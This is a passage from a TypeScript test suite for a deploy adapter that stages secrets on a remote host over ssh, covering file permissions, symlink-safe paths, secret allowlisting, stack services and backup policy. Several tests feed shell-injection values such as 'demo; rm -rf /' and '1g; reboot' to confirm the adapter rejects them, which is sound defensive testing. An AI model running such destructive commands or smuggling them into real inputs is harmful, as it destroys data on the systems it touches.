   * `MemoryShellProvider` keys its errors on the exact command string, and the
   * staged path is 16 random bytes  -  so the failure has to be installed by
   * pattern rather than by key. The call is still recorded before it throws,
   * so `stagedPath` can find it afterwards.
   */
  const failingDeploy = async (message: string) => {
    const it = await withEnvFile("STRIPE_KEY=sk_live_1\n");
    const inner = it.shell.run.bind(it.shell);
    it.shell.run = (async (
      command: string | string[],
      options: Record<string, unknown>,
    ) => {
      const recorded = await inner(command, options);
      const key = Array.isArray(command) ? command.join(" ") : command;
      if (/bay apps deploy -/.test(key)) {
        throw new AlephaError(message);
      }
      return recorded;
    }) as typeof it.shell.run;
    return it;
  };

  it("stages the assignments on the host and hands the deploy their path", async () => {
    const { adapter, shell } = await withEnvFile("STRIPE_KEY=sk_live_1\n");

    await adapter.deploy(context(), run);

    expect(sentPayload(shell)).toBe("STRIPE_KEY=sk_live_1\n");
    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps deploy - " +
          `--name demo --env production --json --secrets-file ${stagedPath(shell)}`,
      ),
    ).toBe(true);
  });

  it("stages the file before the deploy that consumes it", async () => {
    /*
      The ordering IS the fix. Bay merges the file during provision  -  before
      the release is swapped in and before the process starts  -  so the app
      boots with its secrets and there is no window where it runs without
      them. A staging call that landed after the deploy would be the old
      after-the-fact push wearing a new name.
    */
    const { adapter, shell } = await withEnvFile("STRIPE_KEY=sk_live_1\n");

    await adapter.deploy(context(), run);

    const staged = shell.calls.findIndex((c) => /cat >/.test(c.command));
    const deployed = shell.calls.findIndex((c) =>
      /bay apps deploy -/.test(c.command),
    );
    expect(staged).toBeGreaterThanOrEqual(0);
    expect(deployed).toBeGreaterThan(staged);
  });

  it("writes the staged file 0600 by setting the umask, never by chmod after", async () => {
    /*
      `scp` would reproduce the LOCAL file's mode, so a developer with a lax
      umask ships a world-readable secrets file  -  and a chmod afterwards
      leaves a window in which it is readable. `umask 077` before the redirect
      means the file is 0600 from the instant it exists.
    */
    const { adapter, shell } = await withEnvFile("STRIPE_KEY=sk_live_1\n");

    await adapter.deploy(context(), run);

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com " +
          `umask 077; cat > ${stagedPath(shell)}`,
      ),
    ).toBe(true);
    expect(shell.wasCalledMatching(/scp/)).toBe(false);
    expect(shell.wasCalledMatching(/chmod/)).toBe(false);
  });

  it("uses an unpredictable path, so nobody can pre-create it", async () => {
    /*
      The other half of the symlink defence. A predictable path under /tmp on a
      shared box can be planted as a link by another user before the deploy
      runs, and `cat >` would write the secrets straight through it. Bay
      refuses a symlink too (O_NOFOLLOW), so both ends have to fail.
    */
    const { adapter, shell } = await withEnvFile("STRIPE_KEY=sk_live_1\n");
    const { adapter: other, shell: otherShell } = await withEnvFile(
      "STRIPE_KEY=sk_live_1\n",
    );

    await adapter.deploy(context(), run);
    await other.deploy(context(), run);

    expect(stagedPath(shell)).toMatch(/^\/tmp\/\.bay-secrets-[0-9a-f]{32}$/);
    expect(stagedPath(shell)).not.toBe(stagedPath(otherShell));
  });

  it("sweeps the staged file when the deploy fails", async () => {
    /*
      `bay apps deploy` reads the file as the deploying user and leaves it,
      and it is plaintext credentials: it goes whatever happened.
    */
    const { adapter, shell } = await failingDeploy("boom");

    await expect(adapter.deploy(context(), run)).rejects.toThrow();

    expect(
      shell.wasCalled(
        `ssh -o BatchMode=yes deploy@bay.example.com rm -f ${stagedPath(shell)}`,
      ),
    ).toBe(true);
  });

  it("keeps the deploy's own error when the sweep also fails", async () => {
    // The sweep runs on a path where something has already gone wrong. An
    // `rm` failure replacing that error would bury the only message that
    // explains the deploy.
    const { adapter, shell } = await failingDeploy("the real failure");
    const inner = shell.run.bind(shell);
    shell.run = (async (
      command: string | string[],
      options: Record<string, unknown>,
    ) => {
      const key = Array.isArray(command) ? command.join(" ") : command;
      if (/rm -f/.test(key)) {
        throw new AlephaError("the sweep failed too");
      }
      return await inner(command, options);
    }) as typeof shell.run;

    await expect(adapter.deploy(context(), run)).rejects.toThrow(
      /the real failure/,
    );
  });

  it("never puts a secret in argv", async () => {
    /*
      The reason stdin was chosen. An argument is in the host's process table
      for every user running `ps`, and in the caller's shell history. Asserting
      on the composed command string rather than on the argv array, because
      `ssh` joins them anyway  -  the string is what actually reaches the host.
    */
    const { adapter, shell } = await withEnvFile("STRIPE_KEY=sk_live_secret\n");

    await adapter.deploy(context(), run);

    for (const call of shell.calls) {
      expect(call.command).not.toContain("sk_live_secret");
    }
  });

  it("takes the file's value over this shell's", async () => {
    /*
      `process.env` is the FALLBACK, not the source. A developer whose shell
      happens to export a stale STRIPE_KEY must still deploy what their
      `.env.production` says  -  otherwise the file everyone reads to know what
      is deployed is not what is deployed.
    */
    const { adapter, shell } = await withEnvFile("STRIPE_KEY=from_the_file\n");

    await withProcessEnv(
      { STRIPE_KEY: "from_the_shell", AMBIENT_ONLY: "from_the_shell" },
      () => adapter.deploy(context(), run),
    );

    const payload = sentPayload(shell);
    expect(payload).toContain("STRIPE_KEY=from_the_file");
    expect(payload).not.toContain("from_the_shell");
    expect(payload).not.toContain("AMBIENT_ONLY");
  });

  it("does not push a key Bay writes itself", async () => {
    // Bay REFUSES these, naming them. Filtering here is what keeps a
    // `.env.production` that legitimately carries APP_SECRET for another
    // platform from failing every Bay deploy.
    const { adapter, shell } = await withEnvFile(
      [
        "APP_SECRET=would-sign-everyone-out",
        "DATABASE_URL=postgres://localhost/dev",
        "S3_ACCESS_KEY_ID=local",
        "STRIPE_KEY=sk_live_1",
      ].join("\n"),
    );

    await adapter.deploy(context(), run);

    expect(sentPayload(shell)).toBe("STRIPE_KEY=sk_live_1\n");
  });

  it("does not push the framework's infra knobs", async () => {
    const { adapter, shell } = await withEnvFile(
      ["LOG_LEVEL=debug", "DEBUG=1", "VITE_PUBLIC_X=1", "STRIPE_KEY=sk"].join(
        "\n",
      ),
    );

    await adapter.deploy(context(), run);

    expect(sentPayload(shell)).toBe("STRIPE_KEY=sk\n");
  });

  it("says so when there is nothing to send, instead of finishing quietly", async () => {
    // The whole bug in one line: a deploy that pushes nothing must not be
    // indistinguishable from a deploy that pushed everything.
    const { adapter, shell, alepha } = await withEnvFile("NODE_ENV=production");
    const said: string[] = [];
    alepha.events.on("log:entry", (e: { message?: string }) => {
      said.push(e.message ?? "");
    });

    await adapter.deploy(context(), run);

    expect(shell.getCallsMatching(/cat >/)).toHaveLength(0);
    expect(said.join("\n")).toMatch(/No secrets to send/);
  });

  it("refuses a value carrying a newline rather than sending half of it", async () => {
    /*
      One KEY=VALUE per line is the format Bay parses, so a newline would
      arrive as a second variable holding a fragment of a private key.

      Written double-quoted with a `\n` escape, because that is the only shape
      that actually produces one: `EnvUtils.parseEnv` splits the file on
      newlines first, then JSON-decodes a double-quoted value  -  which is how
      Lore Deploy's injected `.env.<env>.local` overrides carry JSON blobs.
    */
    const { adapter, shell, fs } = await setup();
    await fs.writeFile(
      "/project/.env.production",
      'PRIVATE_KEY="line one\\nline two"',
    );

    await expect(adapter.deploy(context(), run)).rejects.toThrow(
      /PRIVATE_KEY contains a newline/,
    );
    expect(shell.getCallsMatching(/cat >/)).toHaveLength(0);
  });

  it("sweeps the staged file after a deploy that succeeded too", async () => {
    const { adapter, shell } = await withEnvFile("STRIPE_KEY=sk_live_1\n");

    await adapter.deploy(context(), run);

    const staged = stagedPath(shell);
    const swept = shell.calls.findIndex(
      (c) =>
        c.command ===
        `ssh -o BatchMode=yes deploy@bay.example.com rm -f ${staged}`,
    );
    const deployed = shell.calls.findIndex((c) =>
      /bay apps deploy -/.test(c.command),
    );
    expect(swept).toBeGreaterThan(deployed);
  });

  it("names the upgrade, and says nothing moved, when the host's `bay` is older than a flag", async () => {
    /*
      Bay's CLI refuses a flag it does not know before it reads the artifact,
      so nothing was unpacked and the release that was serving still is: a
      deploy that failed before anything moved and one that failed half-way
      want opposite reactions, and only the message can tell them apart.
    */
    const { adapter } = await failingDeploy("Unknown flag: --secrets-file");

    await expect(adapter.deploy(context(), run)).rejects.toThrow(
      /older than this deploy[\s\S]*install\.sh[\s\S]*Nothing was deployed/,
    );
  });

  it("reports what it staged, naming the keys", async () => {
    const { adapter, alepha } = await withEnvFile(
      "STRIPE_KEY=sk\nMAILER_DSN=smtp://x\n",
    );
    const said: string[] = [];
    alepha.events.on("log:entry", (e: { message?: string }) => {
      said.push(e.message ?? "");
    });

    await adapter.deploy(context(), run);

    expect(said.join("\n")).toMatch(/Staged MAILER_DSN, STRIPE_KEY/);
    expect(said.join("\n")).toMatch(/boots with them/);
  });

  it("takes a declared secret from the job environment when CI has no .env file", async () => {
    /*
      How CI actually works: the runner checks out, builds, and holds the
      secrets in the job environment. There is no `.env.production` on disk and
      there should not be one. Without a key source that survives that, the
      allowlist would be the file's keys  -  of which there are none  -  and the
      value fallback could never fire.

      The manifest is that source: `dist/manifest.json`'s `secrets` and
      `variables` are every key the app declares via `$env`, captured at build
      time.
    */
    const { adapter, shell } = await withManifest(["STRIPE_KEY", "MAILER_DSN"]);

    await withProcessEnv(
      { STRIPE_KEY: "sk_live_from_ci", MAILER_DSN: "smtp://ci" },
      () => adapter.deploy(context(), run),
    );

    expect(sentPayload(shell)).toBe(
      "MAILER_DSN=smtp://ci\nSTRIPE_KEY=sk_live_from_ci\n",
    );
  });

  it("does not push a process.env variable the app never declared", async () => {
    /*
      The security-relevant test of the whole fallback. Reading `process.env`
      puts the deploying shell's entire environment within reach, and the ONLY
      thing standing between it and an app's `.env` is that the key set comes
      from the manifest rather than from `process.env` itself.

      Real names, not placeholders: these are what is actually sitting in the
      environment of the runner that deploys this repo.
    */
    const { adapter, shell } = await withManifest(["STRIPE_KEY"]);

    await withProcessEnv(
      {
        STRIPE_KEY: "sk_live_1",
        AWS_SECRET_ACCESS_KEY: "must-not-travel",
        GITHUB_TOKEN: "must-not-travel",
        LORE_API_KEY: "must-not-travel",
        CLOUDFLARE_API_TOKEN: "must-not-travel",
      },
      () => adapter.deploy(context(), run),
    );

    expect(sentPayload(shell)).toBe("STRIPE_KEY=sk_live_1\n");
    expect(sentPayload(shell)).not.toContain("must-not-travel");
    // PATH is set in every process there has ever been, and is the cheapest
    // proof that the key set is not an enumeration of `process.env`.
    expect(sentPayload(shell)).not.toContain("PATH=");
  });

  it("pushes nothing at all when there is neither a manifest nor a file", async () => {
    // With no allowlist from either source there are no keys to resolve, so
    // `process.env` is never consulted  -  however full of secrets it is. This
    // is the property that makes the fallback safe, asserted directly.
    const { adapter, shell } = await setup();

    await withProcessEnv(
      { STRIPE_KEY: "sk_live_1", AWS_SECRET_ACCESS_KEY: "must-not-travel" },
      () => adapter.deploy(context(), run),
    );

    expect(shell.getCallsMatching(/cat >/)).toHaveLength(0);
  });

  it("keeps Bay-owned and framework keys out even when the app declares them", async () => {
    /*
      A declared key is not automatically a pushable one. An app may perfectly
      well read DATABASE_URL and LOG_LEVEL through `$env`  -  they will be in the
      manifest  -  and both are the platform's to write. Bay refuses APP_SECRET
      outright, so a push containing it fails the deploy rather than landing.
    */
    const { adapter, shell } = await withManifest([
      "APP_SECRET",
      "DATABASE_URL",
      "LOG_LEVEL",
      "STRIPE_KEY",
    ]);

    await withProcessEnv(
      {
        APP_SECRET: "would-sign-everyone-out",
        DATABASE_URL: "postgres://a-laptop/dev",
        LOG_LEVEL: "debug",
        STRIPE_KEY: "sk_live_1",
      },
      () => adapter.deploy(context(), run),
    );

    expect(sentPayload(shell)).toBe("STRIPE_KEY=sk_live_1\n");
  });

  it("says which keys it dropped, rather than dropping them quietly", async () => {
    const { adapter, alepha } = await withManifest([
      "DATABASE_URL",
      "STRIPE_KEY",
    ]);
    const said: string[] = [];
    alepha.events.on("log:entry", (e: { message?: string }) => {
      said.push(e.message ?? "");
    });

    await withProcessEnv(
      { DATABASE_URL: "postgres://a-laptop/dev", STRIPE_KEY: "sk" },
      () => adapter.deploy(context(), run),
    );

    expect(said.join("\n")).toMatch(/Not pushed[\s\S]*DATABASE_URL/);
  });

  it("stages nothing for a static site, which has no process to configure", async () => {
    /*
      Bay refuses `--secrets-file` on a static site with a 400  -  it has no
      `.env` because it has no process. Sending one anyway would fail the
      deploy of a site that happens to carry a `.env.production`, for a payload
      that could never have applied.
    */
    const { adapter, shell, alepha } = await withEnvFile("STRIPE_KEY=sk\n");
    alepha.store.mut(buildOptions, (current) => ({
      ...current,
      runtime: "static" as BuildRuntimeDeclaration,
    }));

    await adapter.deploy(context(), run);

    expect(shell.getCallsMatching(/cat >/)).toHaveLength(0);
    expect(shell.wasCalledMatching(/--secrets-file/)).toBe(false);
  });

  it("keeps `secrets()` as an explicit no-op, not a deleted override", async () => {
    /*
      An empty `secrets()` on this adapter is exactly what the original bug
      looked like, so this is here to say the emptiness is now the answer: the
      secrets rode the deploy, and `InfraOrchestrator.up()` calling this
      afterwards has nothing left to do.

      Asserting on the SHELL rather than on the method's return, because "did
      nothing" is only meaningful as "spoke to no host".
    */
    const { adapter, shell } = await withEnvFile("STRIPE_KEY=sk\n");

    await adapter.secrets();

    expect(shell.calls).toHaveLength(0);
  });

  it("refuses an app name that would reach the remote shell", async () => {
    const { adapter, shell } = await withEnvFile("STRIPE_KEY=sk\n");

    await expect(
      adapter.deploy(context({ project: "demo; rm -rf /" }), run),
    ).rejects.toThrow(AlephaError);
    expect(shell.calls).toHaveLength(0);
  });
});

describe("BayAdapter  -  the Bay-owned key list", () => {
  it("still matches Bay's own, which is the authority", async () => {
    /*
      A guard across products: a key added to Bay's `BAY_OWNED_KEYS` breaks
      nothing here, the adapter simply starts pushing it, and Bay starts
      refusing every deploy of any app that sets it. Bay's list is the
      authority, and it is in this repository, so this reads its source.
    */
    const source = await readFile(
      new URL(
        "../../../../../../../bay/src/helpers/appEnv.ts",
        import.meta.url,
      ),
      "utf8",
    );
    const block = source.match(
      /export const BAY_OWNED_KEYS = \[([\s\S]*?)\];/,
    )?.[1];
    expect(block, "BAY_OWNED_KEYS not found in appEnv.ts").toBeTruthy();
    const bayKeys = [...(block as string).matchAll(/"([A-Z0-9_]+)"/g)]
      .map((m) => m[1])
      .sort();

    expect(bayKeys.length).toBeGreaterThan(0);
    expect([...BAY_OWNED_SECRET_KEYS].sort()).toEqual(bayKeys);
    // One set with two names, never two copies: Lore reads the exported one
    // and the adapter filters with its own, and a second literal here would
    // let either drift with only the other guarded.
    expect(BayAdapter.BAY_OWNED_KEYS).toBe(BAY_OWNED_SECRET_KEYS);
  });
});

describe("BayAdapter  -  inspect reports the secrets that are set", () => {
  const inspecting = async (listBody: string, envBody: string) => {
    const { adapter, shell } = await setup();
    shell.configure({
      outputs: {
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps list --json":
          listBody,
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps env demo/production --names":
          envBody,
      },
    });
    return { state: await adapter.inspect(context(), run), shell };
  };

  const deployed = JSON.stringify([
    {
      name: "demo",
      env: "production",
      domains: ["demo.example.com"],
      release: "r-1",
    },
  ]);

  it("asks the host rather than answering an empty list from memory", async () => {
    // `secrets: []` used to mean "this adapter cannot answer" and read as
    // "none are configured"  -  the same silence that let a whole
    // `.env.production` go unpushed.
    const { state } = await inspecting(
      deployed,
      JSON.stringify({
        app: ["MAILER_DSN", "STRIPE_KEY"],
        bayOwned: ["APP_SECRET"],
      }),
    );

    expect(state.secrets).toEqual([
      { name: "MAILER_DSN", deployed: true },
      { name: "STRIPE_KEY", deployed: true },
    ]);
  });

  it("leaves Bay's own keys out, so the app's two are not drowned in them", async () => {
    const { state } = await inspecting(
      deployed,
      JSON.stringify({
        app: ["STRIPE_KEY"],
        bayOwned: ["APP_SECRET", "DATABASE_URL", "SERVER_PORT"],
      }),
    );

    expect(state.secrets.map((s) => s.name)).toEqual(["STRIPE_KEY"]);
  });

  it("names the upgrade when the host's `bay` does not know `env --names`", async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      outputs: {
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps list --json":
          deployed,
      },
      errors: {
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps env demo/production --names":
          "Unknown flag: --names",
      },
    });

    await expect(adapter.inspect(context(), run)).rejects.toThrow(
      /older than this deploy/,
    );
  });

  it("does not ask about an app that is not deployed there", async () => {
    // Nothing deployed means no instance and no `.env`, so the empty list is
    // the true answer rather than a stand-in for one  -  and asking would be a
    // round trip that can only fail.
    const { state, shell } = await inspecting("[]", "{}");

    expect(state.secrets).toEqual([]);
    expect(shell.getCallsMatching(/bay apps env/)).toHaveLength(0);
  });
});

describe("BayAdapter  -  deploying into a stack environment", () => {
  const LIST =
    "ssh -o BatchMode=yes deploy@bay.example.com bay apps list --json";

  /*
    What `bay apps list --json` answers for `crm/staging` once its compose file is
    applied: the app service `api` runs `demo` (its `x-lore.app`), next to a
    Postgres Compose runs. A standalone `demo/staging` is there too, so a
    filter on the app name alone would pick the wrong instance.
  */
  const stackListing = JSON.stringify([
    {
      name: "demo",
      env: "staging",
      domains: ["old.example.com"],
      release: "r-0",
    },
    {
      name: "crm.api",
      env: "staging",
      domains: ["api.crm-staging.example.com"],
      release: "r-7",
      stack: "crm",
      service: "api",
      serviceKind: "app",
      stackApp: "demo",
    },
    {
      name: "crm.db",
      env: "staging",
      release: "",
      stack: "crm",
      service: "db",
      serviceKind: "service",
    },
  ]);

  const inStack = (overrides: Record<string, unknown> = {}) =>
    context({
      env: "staging",
      options: { host: "deploy@bay.example.com", stack: "crm", ...overrides },
    });

  const withListing = async (body: string) => {
    const ready = await setup();
    ready.shell.configure({ outputs: { [LIST]: body } });
    return ready;
  };

  it("redeploys only the service whose x-lore.app names this app", async () => {
    const { adapter, shell } = await withListing(stackListing);

    await adapter.deploy(inStack(), run);

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps deploy - --name crm.api --env staging --json",
      ),
    ).toBe(true);
    expect(
      shell.getCallsMatching(/bay apps deploy - --name demo/),
    ).toHaveLength(0);
  });

  it("carries the backup policy to the stack's service too", async () => {
    // Bay rewrites `<stack>/<env>/<service>` into the member's own name and
    // keeps every other flag, so the member gets the app's layer like a
    // standalone app does.
    const { adapter, shell } = await withListing(stackListing);

    await adapter.deploy(
      inStack({ backup: { schedule: { every: "6h" } } }),
      run,
    );

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps deploy - --name crm.api --env staging --json " +
          `--backup-policy '{"schedule":{"every":"6h"}}'`,
      ),
    ).toBe(true);
  });

  it("finds the service by app name, not by service name", async () => {
    const { adapter, shell } = await withListing(
      JSON.stringify([
        {
          name: "crm.web",
          env: "staging",
          release: "",
          stack: "crm",
          service: "web",
          serviceKind: "app",
          stackApp: "demo",
        },
      ]),
    );

    await adapter.deploy(inStack(), run);

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps deploy - --name crm.web --env staging --json",
      ),
    ).toBe(true);
  });

  it("takes $BAY_STACK over the config", async () => {
    const { adapter, shell } = await withListing(stackListing);
    process.env.BAY_STACK = "crm";
    try {
      await adapter.deploy(
        context({
          env: "staging",
          options: { host: "deploy@bay.example.com" },
        }),
        run,
      );
    } finally {
      delete process.env.BAY_STACK;
    }

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps deploy - --name crm.api --env staging --json",
      ),
    ).toBe(true);
  });

  it("keeps a configured domain off a stack service, which its stack routes", async () => {
    const { adapter, shell } = await withListing(stackListing);

    await adapter.deploy(inStack({ domain: "demo.example.com" }), run);

    expect(shell.getCallsMatching(/--domain/)).toHaveLength(0);
  });

  it("refuses before packing when no service runs this app", async () => {
    const { adapter, shell } = await withListing(
      JSON.stringify([
        {
          name: "crm.api",
          env: "staging",
          release: "",
          stack: "crm",
          service: "api",
          serviceKind: "app",
          stackApp: "other",
        },
      ]),
    );

    await expect(adapter.deploy(inStack(), run)).rejects.toThrow(
      /No service of stack crm\/staging .* runs demo; its app services are api \(other\)/,
    );
    expect(shell.getCallsMatching(/pack/)).toHaveLength(0);
  });

  it("says to deploy the stack first when its environment has no app service", async () => {
    const { adapter } = await withListing("[]");

    await expect(adapter.deploy(inStack(), run)).rejects.toThrow(
      /Stack crm\/staging on deploy@bay\.example\.com has no app service\. Deploy the stack first/,
    );
  });

  it("refuses two services running the same app", async () => {
    const twice = JSON.parse(stackListing);
    twice.push({ ...twice[1], name: "crm.api2", service: "api2" });
    const { adapter } = await withListing(JSON.stringify(twice));

    await expect(adapter.deploy(inStack(), run)).rejects.toThrow(
      /has 2 services running demo \(api, api2\)/,
    );
  });

  it("refuses a stack name Bay would refuse, before anything runs", async () => {
    const { adapter, shell } = await setup();

    await expect(
      adapter.deploy(inStack({ stack: "crm.prod" }), run),
    ).rejects.toThrow(/Refusing to put stack "crm\.prod"/);
    expect(shell.calls).toHaveLength(0);
  });

  it("refuses a service name that is not one, even from the Bay", async () => {
    const { adapter } = await withListing(
      JSON.stringify([
        {
          name: "crm.x",
          env: "staging",
          release: "",
          stack: "crm",
          service: "x; rm -rf /",
          serviceKind: "app",
          stackApp: "demo",
        },
      ]),
    );

    await expect(adapter.deploy(inStack(), run)).rejects.toThrow(
      /Refusing to put service/,
    );
  });

  it("reports the stack service in status, with its own secrets", async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      outputs: {
        [LIST]: stackListing,
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps env crm.api/staging --names":
          JSON.stringify({ app: ["STRIPE_KEY"], bayOwned: ["APP_SECRET"] }),
      },
    });

    const state = await adapter.inspect(inStack(), run);

    expect(state.workers).toEqual([
      {
        name: "crm/staging/api",
        exists: true,
        detail: "api.crm-staging.example.com",
        version: "r-7",
      },
    ]);
    expect(state.secrets).toEqual([{ name: "STRIPE_KEY", deployed: true }]);
  });

  it("refuses to tear down one service of a stack", async () => {
    const { adapter, shell } = await setup();

    await expect(adapter.teardown(inStack(), run)).rejects.toThrow(
      /bay stacks destroy crm\/staging/,
    );
    expect(shell.calls).toHaveLength(0);
  });
});

describe("BayAdapter  -  the slice of a universal artifact", () => {
  // One build for node, workerd and bun (#Q5007): Bay runs the first node or
  // bun slice in declared order, so the deploy names the slice only when that
  // order would not land on it.
  const withSlices = async (runtimes: string[]) => {
    const it = await setup();
    await it.fs.writeFile(
      "/project/dist/manifest.json",
      JSON.stringify({
        manifestVersion: 2,
        runtimes: runtimes.map((runtime) => ({
          runtime,
          entry: `index.${runtime}.js`,
        })),
        resources: {
          hasDatabase: false,
          hasBucket: false,
          hasAnalytics: false,
          hasKV: false,
          hasQueue: false,
          hasCron: false,
          hasWebSocket: false,
        },
        crons: [],
        project: "demo",
        secrets: [],
        variables: [],
      }),
    );
    return it;
  };
  const on = (runtime?: "node" | "bun") =>
    context({ options: { host: "deploy@bay.example.com", runtime } });

  it("names bun when the artifact declares node first", async () => {
    const { adapter, shell } = await withSlices(["node", "workerd", "bun"]);

    await adapter.deploy(on("bun"), run);

    const [call] = shell.getCallsMatching(/bay apps deploy -/);
    expect(call.command).toContain("--runtime bun");
  });

  it("names nothing when the declared order already lands on it", async () => {
    const { adapter, shell } = await withSlices(["node", "workerd", "bun"]);
    await adapter.deploy(on("node"), run);
    await adapter.deploy(on(), run);

    const bun = await withSlices(["bun"]);
    await bun.adapter.deploy(on("bun"), run);

    expect(shell.wasCalledMatching(/--runtime/)).toBe(false);
    expect(bun.shell.wasCalledMatching(/--runtime/)).toBe(false);
  });
});

describe("BayAdapter  -  the backup policy that rides the deploy", () => {
  const withBackup = (backup: unknown) =>
    context({ options: { host: "deploy@bay.example.com", backup } });

  const policy = {
    enabled: true,
    schedule: { every: "6h" },
    onDeploy: true,
    retention: { keep: 10, daily: 7, weekly: 4, monthly: 6, timezone: "UTC" },
    verify: "168h",
  };

  it("sends the environment's `backup` as inline JSON on `bay apps deploy`", async () => {
    const { adapter, shell } = await setup();

    await adapter.deploy(withBackup(policy), run);

    const [call] = shell.getCallsMatching(/bay apps deploy -/);
    const sent = /--backup-policy '([^']*)'/.exec(call.command)?.[1];
    expect(sent).toBeDefined();
    expect(JSON.parse(sent as string)).toEqual(policy);
  });

  it("sends nothing when the environment sets no `backup`", async () => {
    // Bay then drops whatever an earlier release declared, which is the point:
    // the policy describes the release being deployed.
    const { adapter, shell } = await setup();

    await adapter.deploy(context(), run);
    await adapter.deploy(withBackup({}), run);

    expect(shell.wasCalledMatching(/--backup-policy/)).toBe(false);
  });

  it("keeps a value with a quote literal for the remote shell", async () => {
    const { adapter, shell } = await setup();

    await adapter.deploy(withBackup({ verify: "it's" }), run);

    const [call] = shell.getCallsMatching(/bay apps deploy -/);
    expect(call.command).toContain(`--backup-policy '{"verify":"it'\\''s"}'`);
  });

  it("offers only the schedule Bay runs: `at`, `timezone` and `jitter` are refused, not dropped", () => {
    const accepts = (backup: unknown) =>
      bayEnvironmentOptionsSchema.safeParse({
        host: "deploy@bay.example.com",
        backup,
      }).success;

    expect(accepts(policy)).toBe(true);
    expect(accepts({ schedule: { cron: "0 3 * * *" } })).toBe(true);
    expect(accepts({ schedule: { at: ["03:00"] } })).toBe(false);
    expect(accepts({ schedule: { every: "6h", timezone: "UTC" } })).toBe(false);
    expect(accepts({ schedule: { every: "6h", jitter: "10m" } })).toBe(false);
    expect(accepts({ schedule: { every: "6h", cron: "0 3 * * *" } })).toBe(
      false,
    );
    expect(accepts({ window: "01:00-06:00" })).toBe(false);
  });

  it("refuses `backup` for a static site before packing anything", async () => {
    const { adapter, shell, alepha } = await setup();
    alepha.store.mut(buildOptions, (current) => ({
      ...current,
      runtime: "static" as BuildRuntimeDeclaration,
    }));

    await expect(adapter.deploy(withBackup(policy), run)).rejects.toThrow(
      /static site: it has no database/,
    );
    expect(shell.wasCalledMatching(/alepha pack/)).toBe(false);
  });

  it("names an old bay that does not know --backup-policy", async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      errors: {
        [`ssh -o BatchMode=yes deploy@bay.example.com bay apps deploy - --name demo --env production --json --backup-policy '{"enabled":true}'`]:
          "Unknown flag: --backup-policy",
      },
    });

    await expect(
      adapter.deploy(withBackup({ enabled: true }), run),
    ).rejects.toThrow(/older than this deploy[\s\S]*Nothing was deployed/);
  });

  it("passes Bay's reason on when it refuses the policy", async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      errors: {
        [`ssh -o BatchMode=yes deploy@bay.example.com bay apps deploy - --name demo --env production --json --backup-policy '{"retention":{"keep":400}}'`]:
          "backup policy: retention.keep: Too big: expected number to be <=365",
      },
    });

    await expect(
      adapter.deploy(withBackup({ retention: { keep: 400 } }), run),
    ).rejects.toThrow(
      /refused this environment's `backup` option[\s\S]*retention\.keep/,
    );
  });

  describe("the option's schema", () => {
    const parse = (backup: unknown) =>
      BayAdapter.options.safeParse({ host: "h", backup });

    it("accepts a full policy as written", () => {
      const result = parse(policy);
      expect(result.success).toBe(true);
      expect(result.data?.backup).toEqual(policy);
    });

    it("refuses a misspelled key rather than dropping it", () => {
      // Bay's decoder refuses unknown fields; stripping one here would send a
      // policy missing the setting the author thought they made.
      expect(parse({ retension: { keep: 3 } }).success).toBe(false);
      expect(parse({ retention: { kep: 3 } }).success).toBe(false);
    });

    it("refuses two schedule shapes at once", () => {
      expect(parse({ schedule: { every: "6h", at: ["03:00"] } }).success).toBe(
        false,
      );
    });

    it("refuses what an app may not ask Bay for", () => {
      expect(parse({ retention: { keep: 0 } }).success).toBe(false);
      expect(parse({ retention: { daily: 366 } }).success).toBe(false);
      expect(parse({ retention: { weekly: -1 } }).success).toBe(false);
      expect(parse({ prune: "lifecycle" }).success).toBe(false);
    });
  });
});

describe("BayAdapter  -  the limits applied after every deploy", () => {
  const withLimits = (options: Record<string, unknown>) =>
    context({ options: { host: "deploy@bay.example.com", ...options } });

  it("applies memory and pids with `bay apps harden` once the deploy is in", async () => {
    // A small host's cap lives in the app's config: nobody has to remember
    // a `bay harden` after each install.
    const { adapter, shell } = await setup();

    await adapter.deploy(withLimits({ memory: "384m", pids: 256 }), run);

    const deployed = shell.calls.findIndex((c) =>
      /bay apps deploy -/.test(c.command),
    );
    const hardened = shell.calls.findIndex(
      (c) =>
        c.command ===
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps harden demo/production --memory 384m --pids 256",
    );
    expect(hardened).toBeGreaterThan(deployed);
  });

  it("hardens a stack's app service under its member name", async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      outputs: {
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps list --json":
          JSON.stringify([
            {
              name: "crm.api",
              env: "staging",
              release: "r-1",
              stack: "crm",
              service: "api",
              serviceKind: "app",
              stackApp: "demo",
            },
          ]),
      },
    });

    await adapter.deploy(
      context({
        env: "staging",
        options: { host: "deploy@bay.example.com", stack: "crm", memory: "1g" },
      }),
      run,
    );

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps harden crm.api/staging --memory 1g",
      ),
    ).toBe(true);
  });

  it("sends no harden when no limit is set, leaving Bay's defaults", async () => {
    const { adapter, shell } = await setup();

    await adapter.deploy(context(), run);

    expect(shell.wasCalledMatching(/bay apps harden/)).toBe(false);
  });

  it("refuses a memory value that is not one before anything runs", async () => {
    const { adapter, shell } = await setup();

    await expect(
      adapter.deploy(withLimits({ memory: "1g; reboot" }), run),
    ).rejects.toThrow(/Refusing to put memory/);
    expect(shell.calls).toHaveLength(0);
  });
});

describe("BayAdapter  -  the replicas it asks for", () => {
  const DEPLOY =
    "ssh -o BatchMode=yes deploy@bay.example.com bay apps deploy - --name demo --env production --json";
  const LIST =
    "ssh -o BatchMode=yes deploy@bay.example.com bay apps list --json";

  const withReplicas = (options: Record<string, unknown>) =>
